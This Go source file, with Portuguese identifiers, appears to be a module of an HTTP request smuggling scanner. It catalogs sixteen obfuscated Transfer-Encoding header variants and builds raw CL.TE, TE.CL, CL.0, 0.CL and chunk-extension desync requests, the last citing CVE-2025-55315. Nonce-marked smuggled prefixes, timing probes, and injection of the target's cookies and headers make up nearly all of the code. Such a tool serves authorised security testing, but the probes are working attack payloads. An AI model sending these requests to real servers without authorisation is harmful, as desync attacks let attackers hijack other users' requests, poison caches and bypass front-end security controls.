package main

import (
	"fmt"
	"strings"
)

type formaTE struct {
	nome  string
	linha string
	por   string
}

var formasTE = []formaTE{
	{"padrao", "Transfer-Encoding: chunked",
		"o caso base: os dois hops vêem o cabeçalho, e a discordância está em qual deles vence o Content-Length"},
	{"espaco-antes-dois-pontos", "Transfer-Encoding : chunked",
		"RFC 9112 proíbe espaço antes do ':'; parser tolerante aceita, parser estrito descarta o cabeçalho"},
	{"tab", "Transfer-Encoding:\tchunked",
		"tab no lugar do espaço depois do ':'"},
	{"sem-espaco", "Transfer-Encoding:chunked",
		"sem espaço nenhum depois do ':'"},
	{"chunked-identity", "Transfer-Encoding: chunked, identity",
		"lista de codificações: quem lê o ÚLTIMO elemento vê identity, quem procura a substring vê chunked"},
	{"identity-chunked", "Transfer-Encoding: identity, chunked",
		"a mesma lista invertida"},
	{"duplicado", "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
		"dois cabeçalhos: um hop usa o primeiro, o outro usa o último"},
	{"duplicado-invertido", "Transfer-Encoding: x\r\nTransfer-Encoding: chunked",
		"a mesma duplicata na ordem contrária"},
	{"cr-embutido", "Transfer-Encoding: \rchunked",
		"CR solto no valor: quem faz trim de espaço em branco vê chunked, quem compara byte a byte não"},
	{"xchunked", "Transfer-Encoding: xchunked",
		"quem casa por substring vê chunked; quem compara o token inteiro não"},
	{"chunked-lixo", "Transfer-Encoding: chunkedx",
		"o mesmo pelo outro lado do token"},
	{"linha-indentada", " Transfer-Encoding: chunked",
		"linha começando com espaço: continuação de cabeçalho (obs-fold) para um, cabeçalho novo para outro"},
	{"nome-quebrado", "Transfer-Encoding\r\n : chunked",
		"obs-fold explícito no meio do nome"},
	{"lf-nu", "X-Ignorar: x\nTransfer-Encoding: chunked",
		"separador LF sem CR: parser que aceita LF nu enxerga um cabeçalho onde o outro enxerga texto"},
	{"underscore", "Transfer_Encoding: chunked",
		"underscore no lugar do hífen: alguns gateways normalizam para hífen"},
	{"maiuscula-valor", "Transfer-Encoding: CHUNKED",
		"valor em caixa alta: comparação sensível a caixa num dos hops"},
}

type classe string

const (
	clTE classe = "cl.te"
	teCL classe = "te.cl"
	cl0  classe = "cl.0"
	zCL  classe = "0.cl"
	h2CL classe = "h2.cl"
	h2TE classe = "h2.te"
	h2CR classe = "h2.crlf"
)

type variante struct {
	Nome        string
	Classe      classe
	Forma       string
	Por         string
	Sonda       func(a *alvo, o *opcoes, nonce string) []byte
	MetodoNonce string
	CorpoNonce  int
	H2          bool
}

func prefixoPendurado(a *alvo, nonce string) string {
	return "GET /" + nonce + " HTTP/1.1\r\n" +
		"Host: " + a.host + "\r\n" +
		"X-Desync-Marker: " + nonce + "\r\n" +
		"X-Desync-Pad: "
}

func prefixoFechado(a *alvo, nonce string, engolir int) string {
	return "POST /" + nonce + " HTTP/1.1\r\n" +
		"Host: " + a.host + "\r\n" +
		"X-Desync-Marker: " + nonce + "\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\n" +
		"Content-Length: " + fmt.Sprint(engolir) + "\r\n\r\n"
}

func cabecalhosExtra(o *opcoes) string {
	var b strings.Builder
	for _, h := range o.headers {
		b.WriteString(strings.TrimRight(h, "\r\n"))
		b.WriteString("\r\n")
	}
	if o.cookie != "" {
		b.WriteString("Cookie: " + o.cookie + "\r\n")
	}
	if o.ua != "" {
		b.WriteString("User-Agent: " + o.ua + "\r\n")
	}
	return b.String()
}

func montarCLTE(te string) func(*alvo, *opcoes, string) []byte {
	return func(a *alvo, o *opcoes, nonce string) []byte {
		corpo := "0\r\n\r\n" + prefixoPendurado(a, nonce)
		var b strings.Builder
		fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
		fmt.Fprintf(&b, "Host: %s\r\n", a.host)
		b.WriteString(cabecalhosExtra(o))
		fmt.Fprintf(&b, "Content-Length: %d\r\n", len(corpo))
		b.WriteString(te + "\r\n")
		b.WriteString("\r\n")
		b.WriteString(corpo)
		return []byte(b.String())
	}
}

func montarTECL(te string) func(*alvo, *opcoes, string) []byte {
	return func(a *alvo, o *opcoes, nonce string) []byte {
		const trailer = "\r\n0\r\n\r\n"
		pref := prefixoFechado(a, nonce, len(trailer))
		cabecaChunk := fmt.Sprintf("%x\r\n", len(pref))
		corpo := cabecaChunk + pref + trailer
		var b strings.Builder
		fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
		fmt.Fprintf(&b, "Host: %s\r\n", a.host)
		b.WriteString(cabecalhosExtra(o))
		fmt.Fprintf(&b, "Content-Length: %d\r\n", len(cabecaChunk))
		b.WriteString(te + "\r\n")
		b.WriteString("\r\n")
		b.WriteString(corpo)
		return []byte(b.String())
	}
}

func montarCL0(a *alvo, o *opcoes, nonce string) []byte {
	corpo := prefixoPendurado(a, nonce)
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	b.WriteString("Content-Type: application/x-www-form-urlencoded\r\n")
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(corpo))
	b.WriteString("\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}

func montar0CL(a *alvo, o *opcoes, nonce string) []byte {
	smug := "GET /" + nonce + " HTTP/1.1\r\n" +
		"Host: " + a.host + "\r\n" +
		"X-Desync-Marker: " + nonce + "\r\n\r\n"
	var b strings.Builder
	fmt.Fprintf(&b, "GET %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "X-Desync-Marker: %s\r\n", nonce)
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(smug))
	b.WriteString("\r\n")
	b.WriteString(smug)
	return []byte(b.String())
}

func montarCLTEChunkExt(a *alvo, o *opcoes, nonce string) []byte {
	corpo := "0;desync=1\r\n\r\n" + prefixoPendurado(a, nonce)
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(corpo))
	b.WriteString("Transfer-Encoding: chunked\r\n")
	b.WriteString("\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}

func montarTECLChunkExt(a *alvo, o *opcoes, nonce string) []byte {
	const trailer = "\r\n0\r\n\r\n"
	pref := prefixoFechado(a, nonce, len(trailer))
	cabecaChunk := fmt.Sprintf("%x;desync=1\r\n", len(pref))
	corpo := cabecaChunk + pref + trailer
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(cabecaChunk))
	b.WriteString("Transfer-Encoding: chunked\r\n")
	b.WriteString("\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}

func requisicaoCanonica(a *alvo, o *opcoes, marca string) []byte {
	var b strings.Builder
	fmt.Fprintf(&b, "GET %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	if marca != "" {
		fmt.Fprintf(&b, "X-Desync-Seq: %s\r\n", marca)
	}
	b.WriteString("Accept: */*\r\n")
	b.WriteString("\r\n")
	return []byte(b.String())
}

func requisicaoNonce(a *alvo, o *opcoes, nonce, metodo string, corpoN int) []byte {
	var b strings.Builder
	fmt.Fprintf(&b, "%s /%s HTTP/1.1\r\n", metodo, nonce)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "X-Desync-Marker: %s\r\n", nonce)
	if metodo != "GET" && metodo != "HEAD" {
		b.WriteString("Content-Type: application/x-www-form-urlencoded\r\n")
		fmt.Fprintf(&b, "Content-Length: %d\r\n", corpoN)
	}
	b.WriteString("\r\n")
	if metodo != "GET" && metodo != "HEAD" {
		b.WriteString(strings.Repeat("x", corpoN))
	}
	return []byte(b.String())
}

func catalogo(o *opcoes) []variante {
	var vs []variante
	formas := formasTE
	if !o.todasTE {
		manter := map[string]bool{"padrao": true, "espaco-antes-dois-pontos": true,
			"tab": true, "chunked-identity": true, "duplicado": true,
			"cr-embutido": true, "xchunked": true, "lf-nu": true}
		formas = nil
		for _, f := range formasTE {
			if manter[f.nome] {
				formas = append(formas, f)
			}
		}
	}
	for _, f := range formas {
		f := f
		vs = append(vs, variante{
			Nome: "CL.TE/" + f.nome, Classe: clTE, Forma: f.nome, Por: f.por,
			Sonda: montarCLTE(f.linha), MetodoNonce: "GET",
		})
		vs = append(vs, variante{
			Nome: "TE.CL/" + f.nome, Classe: teCL, Forma: f.nome, Por: f.por,
			Sonda: montarTECL(f.linha), MetodoNonce: "POST", CorpoNonce: 7,
		})
	}
	vs = append(vs, variante{
		Nome: "CL.0", Classe: cl0, Por: "o back-end não lê corpo neste caminho; o front-end lê",
		Sonda: montarCL0, MetodoNonce: "GET",
	})
	vs = append(vs, variante{
		Nome: "0.CL", Classe: zCL, Por: "o front-end ignora o Content-Length; o back-end espera por ele",
		Sonda: montar0CL, MetodoNonce: "GET",
	})
	vs = append(vs, variante{
		Nome: "CL.TE/chunk-ext", Classe: clTE, Forma: "chunk-ext",
		Por:   "extensão de chunk `0;ext=val`: um hop a ignora e fecha o corpo, o outro não (CVE-2025-55315)",
		Sonda: montarCLTEChunkExt, MetodoNonce: "GET",
	})
	vs = append(vs, variante{
		Nome: "TE.CL/chunk-ext", Classe: teCL, Forma: "chunk-ext",
		Por:   "extensão de chunk na linha de tamanho do primeiro chunk, no espelho TE.CL (CVE-2025-55315)",
		Sonda: montarTECLChunkExt, MetodoNonce: "POST", CorpoNonce: 7,
	})
	return filtrar(vs, o)
}

func filtrar(vs []variante, o *opcoes) []variante {
	if len(o.classes) == 0 {
		return vs
	}
	var out []variante
	for _, v := range vs {
		for _, c := range o.classes {
			if string(v.Classe) == c {
				out = append(out, v)
				break
			}
		}
	}
	return out
}

func tempoCLTE(a *alvo, o *opcoes) []byte {
	corpo := "1\r\nA\r\nX"
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	b.WriteString("Content-Length: 4\r\n")
	b.WriteString("Transfer-Encoding: chunked\r\n\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}

func tempoTECL(a *alvo, o *opcoes) []byte {
	corpo := "0\r\n\r\nX"
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(corpo))
	b.WriteString("Transfer-Encoding: chunked\r\n\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}

func tempoBase(a *alvo, o *opcoes) []byte {
	corpo := "hello"
	var b strings.Builder
	fmt.Fprintf(&b, "POST %s HTTP/1.1\r\n", a.caminho)
	fmt.Fprintf(&b, "Host: %s\r\n", a.host)
	b.WriteString(cabecalhosExtra(o))
	fmt.Fprintf(&b, "Content-Length: %d\r\n", len(corpo))
	b.WriteString("\r\n")
	b.WriteString(corpo)
	return []byte(b.String())
}
